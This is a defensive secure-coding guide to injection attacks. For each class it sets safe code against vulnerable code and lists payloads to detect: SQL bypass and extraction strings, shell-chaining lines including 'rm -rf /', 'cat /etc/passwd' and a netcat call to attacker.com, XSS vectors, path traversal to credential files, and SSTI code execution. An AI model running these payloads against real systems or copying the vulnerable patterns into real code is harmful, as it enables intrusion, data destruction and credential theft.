# Injection Attack Prevention

## SQL Injection

### ✅ Secure Patterns

```javascript
// Parameterized queries - Node.js with pg
const { Pool } = require('pg');
const pool = new Pool();

async function getUser(userId) {
  const result = await pool.query(
    'SELECT * FROM users WHERE id = $1',
    [userId]
  );
  return result.rows[0];
}

// Using ORM (Sequelize)
const user = await User.findOne({
  where: { id: userId }
});

// Prepared statements
const stmt = db.prepare('SELECT * FROM users WHERE email = ?');
const user = stmt.get(email);
```

```python
# Python with psycopg2
import psycopg2

def get_user(user_id):
    cursor.execute(
        "SELECT * FROM users WHERE id = %s",
        (user_id,)
    )
    return cursor.fetchone()

# SQLAlchemy ORM
user = session.query(User).filter(User.id == user_id).first()

# SQLAlchemy Core with text()
from sqlalchemy import text
result = conn.execute(
    text("SELECT * FROM users WHERE id = :id"),
    {"id": user_id}
)
```

### ❌ Vulnerable Patterns

```javascript
// CRITICAL: String concatenation
const query = `SELECT * FROM users WHERE id = ${userId}`;
const query = "SELECT * FROM users WHERE name = '" + name + "'";

// CRITICAL: Template literals without parameterization
db.query(`DELETE FROM users WHERE id = ${req.params.id}`);

// HIGH: Dynamic table/column names
const query = `SELECT * FROM ${tableName}`;  // Needs allowlist validation
```

### SQL Injection Payloads to Detect

```sql
-- Authentication bypass
' OR '1'='1
' OR '1'='1' --
admin'--
' UNION SELECT NULL--

-- Data extraction
' UNION SELECT username, password FROM users--
' UNION SELECT table_name, NULL FROM information_schema.tables--

-- Blind SQL injection
' AND (SELECT COUNT(*) FROM users) > 0--
' AND SUBSTRING(username,1,1)='a'--

-- Time-based blind
'; WAITFOR DELAY '0:0:5'--
' AND SLEEP(5)--
```

---

## NoSQL Injection

### ✅ Secure MongoDB Patterns

```javascript
// Using Mongoose with schema validation
const userSchema = new mongoose.Schema({
  username: {
    type: String,
    required: true,
    match: /^[a-zA-Z0-9_]+$/
  }
});

// Safe query
const user = await User.findOne({
  username: sanitizedUsername
});

// Explicitly convert to string
const user = await User.findOne({
  _id: String(userId)
});
```

### ❌ Vulnerable NoSQL Patterns

```javascript
// CRITICAL: Unsanitized object injection
app.post('/login', async (req, res) => {
  const user = await User.findOne({
    username: req.body.username,
    password: req.body.password  // Attacker sends: { "$gt": "" }
  });
});

// Payload: { "username": "admin", "password": { "$gt": "" } }
// This bypasses password check!

// CRITICAL: $where injection
User.find({ $where: `this.name === '${name}'` });

// Payload: name = "'; return true; //"
```

### Secure NoSQL Practices

```javascript
// Sanitize input to prevent operator injection
function sanitizeInput(input) {
  if (typeof input === 'object' && input !== null) {
    // Remove MongoDB operators
    const sanitized = {};
    for (const [key, value] of Object.entries(input)) {
      if (!key.startsWith('$')) {
        sanitized[key] = sanitizeInput(value);
      }
    }
    return sanitized;
  }
  return input;
}

// Or use mongo-sanitize package
const sanitize = require('mongo-sanitize');
const cleanInput = sanitize(req.body);
```

---

## Command Injection

### ✅ Secure Patterns

```javascript
// Use execFile instead of exec (no shell)
const { execFile } = require('child_process');

execFile('ls', ['-la', directory], (error, stdout) => {
  // Safe: arguments are passed as array
});

// Use spawn with shell: false
const { spawn } = require('child_process');
const ls = spawn('ls', ['-la', userDir], { shell: false });

// Validate input against allowlist
const allowedCommands = ['status', 'version', 'help'];
if (!allowedCommands.includes(command)) {
  throw new Error('Invalid command');
}
```

```python
# Use subprocess with shell=False
import subprocess
import shlex

# Safe: arguments as list
subprocess.run(['ls', '-la', directory], check=True)

# If you must use shell, use shlex.quote
safe_dir = shlex.quote(user_input)
subprocess.run(f'ls -la {safe_dir}', shell=True)
```

### ❌ Vulnerable Patterns

```javascript
// CRITICAL: Shell command with user input
const { exec } = require('child_process');
exec(`ls -la ${userInput}`);  // userInput: "; rm -rf /"

// CRITICAL: eval with user input
eval(userCode);

// HIGH: Dynamic require
require(userInput);
```

### Command Injection Payloads

```bash
# Command chaining
; id
&& cat /etc/passwd
|| whoami
| nc attacker.com 4444

# Command substitution
$(whoami)
`id`

# Newline injection
%0a id
\n cat /etc/passwd
```

---

## Cross-Site Scripting (XSS)

### ✅ Secure Patterns

```javascript
// Use templating engine with auto-escaping
// EJS (auto-escape by default with <%= %>)
<p><%= userInput %></p>

// React (auto-escapes by default)
return <div>{userInput}</div>;

// Manual escaping
const escapeHtml = (str) => {
  const escapeMap = {
    '&': '&amp;',
    '<': '&lt;',
    '>': '&gt;',
    '"': '&quot;',
    "'": '&#x27;',
    '/': '&#x2F;'
  };
  return str.replace(/[&<>"'/]/g, char => escapeMap[char]);
};

// DOMPurify for HTML content
const DOMPurify = require('dompurify');
const cleanHtml = DOMPurify.sanitize(userHtml);

// Content-Security-Policy header
app.use((req, res, next) => {
  res.setHeader('Content-Security-Policy',
    "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'");
  next();
});
```

### ❌ Vulnerable Patterns

```javascript
// CRITICAL: innerHTML with user input
element.innerHTML = userInput;

// CRITICAL: document.write
document.write(userInput);

// CRITICAL: React dangerouslySetInnerHTML
<div dangerouslySetInnerHTML={{ __html: userInput }} />

// HIGH: href with javascript:
<a href={userUrl}>Link</a>  // userUrl: "javascript:alert(1)"

// HIGH: eval-like functions
setTimeout(userInput, 1000);
new Function(userInput)();
```

### XSS Payloads to Detect

```html
<!-- Basic -->
<script>alert('XSS')</script>

<!-- Event handlers -->
<img src=x onerror="alert('XSS')">
<svg onload="alert('XSS')">
<body onload="alert('XSS')">

<!-- Attribute injection -->
" onmouseover="alert('XSS')
' onfocus='alert(1)' autofocus='

<!-- URL-based -->
javascript:alert('XSS')
data:text/html,<script>alert('XSS')</script>

<!-- Encoded -->
&#x3C;script&#x3E;alert('XSS')&#x3C;/script&#x3E;
%3Cscript%3Ealert('XSS')%3C/script%3E
```

---

## Cross-Site Request Forgery (CSRF)

### ✅ Secure Patterns

```javascript
// Using csurf middleware
const csrf = require('csurf');
const csrfProtection = csrf({ cookie: true });

app.get('/form', csrfProtection, (req, res) => {
  res.render('form', { csrfToken: req.csrfToken() });
});

app.post('/transfer', csrfProtection, (req, res) => {
  // Token automatically validated
});

// In form
<input type="hidden" name="_csrf" value="<%= csrfToken %>">

// SameSite cookies
res.cookie('session', sessionId, {
  sameSite: 'strict',  // or 'lax'
  secure: true,
  httpOnly: true
});

// Double-submit cookie pattern
app.post('/api/action', (req, res) => {
  const cookieToken = req.cookies['csrf-token'];
  const headerToken = req.headers['x-csrf-token'];

  if (!cookieToken || cookieToken !== headerToken) {
    return res.status(403).json({ error: 'Invalid CSRF token' });
  }
});
```

### CSRF Prevention Checklist

- [ ] Use anti-CSRF tokens for state-changing requests
- [ ] Set SameSite cookie attribute
- [ ] Verify Origin/Referer headers
- [ ] Use custom headers for API requests
- [ ] Require re-authentication for sensitive actions

---

## LDAP Injection

### ✅ Secure LDAP

```javascript
// Escape LDAP special characters
function escapeLDAP(str) {
  return str.replace(/[\\*()\\u0000]/g, (char) => {
    return '\\' + char.charCodeAt(0).toString(16).padStart(2, '0');
  });
}

// Use parameterized queries with ldapjs
const ldap = require('ldapjs');
const client = ldap.createClient({ url: 'ldap://localhost:389' });

const safeName = escapeLDAP(userName);
const filter = new ldap.filters.EqualityFilter({
  attribute: 'cn',
  value: safeName
});
```

### ❌ Vulnerable LDAP

```javascript
// CRITICAL: String concatenation
const filter = `(cn=${username})`;
// Payload: username = "*)(uid=*))(|(uid=*"
```

---

## XPath Injection

### ✅ Secure XPath

```javascript
// Parameterized XPath (if supported)
const xpath = require('xpath');
const dom = require('xmldom').DOMParser;

// Validate and escape input
function escapeXPath(str) {
  if (!str.includes("'")) return `'${str}'`;
  if (!str.includes('"')) return `"${str}"`;
  return `concat('${str.replace(/'/g, "',\"'\",'")}')`;
}

const safeUser = escapeXPath(username);
const query = `//user[name=${safeUser}]`;
```

### ❌ Vulnerable XPath

```javascript
// CRITICAL: Direct concatenation
const query = `//user[name='${username}' and password='${password}']`;
// Payload: username = "' or '1'='1"
```

---

## Path Traversal

### ✅ Secure File Access

```javascript
const path = require('path');

function safeJoin(baseDir, userPath) {
  const resolvedPath = path.resolve(baseDir, userPath);

  // Ensure the resolved path starts with baseDir
  if (!resolvedPath.startsWith(path.resolve(baseDir) + path.sep)) {
    throw new Error('Path traversal detected');
  }

  return resolvedPath;
}

// Usage
app.get('/files/:filename', (req, res) => {
  try {
    const filePath = safeJoin('/uploads', req.params.filename);
    res.sendFile(filePath);
  } catch (e) {
    res.status(400).send('Invalid filename');
  }
});
```

### ❌ Vulnerable Patterns

```javascript
// CRITICAL: Direct path concatenation
app.get('/files/:filename', (req, res) => {
  res.sendFile('/uploads/' + req.params.filename);
  // Payload: filename = "../../../etc/passwd"
});
```

### Path Traversal Payloads

```
../../../etc/passwd
..\\..\\..\\windows\\system32\\config\\sam
....//....//....//etc/passwd
..%2f..%2f..%2fetc/passwd
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd
..%252f..%252f..%252fetc/passwd
```

---

## Template Injection

### ✅ Secure Template Usage

```javascript
// Separate user data from template syntax
const template = '{{name}} ordered {{item}}';
const rendered = Mustache.render(template, {
  name: escapeHtml(userName),
  item: escapeHtml(itemName)
});

// Never let users control template syntax
```

### ❌ Vulnerable Patterns

```javascript
// CRITICAL: User input in template
const template = req.body.template;
const rendered = nunjucks.renderString(template, data);
// Payload: {{ constructor.constructor('return process')().exit() }}

// CRITICAL: Pug/Jade
pug.render(`h1 ${userInput}`);
```

### SSTI Payloads

```
{{7*7}}
${7*7}
<%= 7*7 %>
{{constructor.constructor('return process')().exit()}}
#{root.process.mainModule.require('child_process').execSync('id')}
```
